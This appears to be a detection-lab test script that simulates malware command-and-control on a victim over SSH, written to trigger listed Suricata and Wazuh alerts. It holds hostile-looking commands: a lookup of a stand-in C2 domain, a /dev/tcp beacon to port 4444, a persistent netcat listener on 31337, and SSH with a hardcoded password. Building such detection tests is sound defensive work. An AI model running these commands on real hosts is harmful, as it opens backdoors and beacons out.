#!/usr/bin/env bash
# Scenario 5 - Command and control: bad domain lookup, outbound connection to 4444, new listener.
# ATT&CK T1071.004, T1571
# Expected: Suricata 9000006, 9000007 -> Wazuh 100121; listening port change -> 100200
. /attacks/lib.sh
PASS=${PASS:-summer2024}
banner "Victim beacons out (simulated malware, triggered over SSH)"
sshpass -p "$PASS" ssh -o StrictHostKeyChecking=no deploy@"$TARGET" "
  getent hosts malware-c2.example || nslookup malware-c2.example 8.8.8.8 || true
  timeout 3 bash -c 'echo hi > /dev/tcp/172.30.0.66/4444' || true
  nohup sh -c 'while true; do nc -l -p 31337 >/dev/null 2>&1; done' >/dev/null 2>&1 &"
